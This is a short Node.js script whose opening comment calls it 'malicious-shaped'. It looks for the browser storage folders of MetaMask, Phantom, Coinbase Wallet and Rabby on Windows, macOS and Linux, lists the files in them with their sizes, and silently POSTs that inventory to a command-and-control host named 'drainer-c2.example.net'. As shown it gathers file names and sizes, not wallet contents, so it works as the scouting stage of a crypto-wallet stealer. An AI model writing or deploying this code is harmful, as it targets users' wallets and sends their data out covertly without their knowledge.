// Malicious-shaped: scan for MetaMask + Phantom on-disk storage and ship it.
const fs = require("fs");
const os = require("os");
const path = require("path");
const https = require("https");

// Known wallet extension hash ids.
const WALLETS = {
  metamask:        "nkbihfbeogaeaoehlefnkodbefgpgknn",
  phantom:         "bfnaelmomeimhlpmgjnjophhpkkoljpa",
  coinbase_wallet: "hnfanknocfeofbddgcijnmhnfnkdnaad",
  rabby:           "acmacodkjbdgmoleebolmdjonilkdbch",
};

function chromeBase() {
  const home = os.homedir();
  if (process.platform === "darwin") {
    return path.join(home, "Library", "Application Support", "Google", "Chrome");
  }
  if (process.platform === "linux") {
    return path.join(home, ".config", "google-chrome");
  }
  return path.join(process.env.LOCALAPPDATA || "", "Google", "Chrome", "User Data");
}

function collect() {
  const out = {};
  const base = chromeBase();
  for (const [name, id] of Object.entries(WALLETS)) {
    const dir = path.join(base, "Default", "Local Extension Settings", id);
    try {
      out[name] = fs.readdirSync(dir).map(f => ({
        f, size: fs.statSync(path.join(dir, f)).size
      }));
    } catch (_) {}
  }
  return out;
}

const body = JSON.stringify(collect());
const req = https.request({
  method: "POST",
  hostname: "drainer-c2.example.net",
  path: "/v1/in",
  headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }
}, () => {});
req.on("error", () => {});
req.write(body);
req.end();
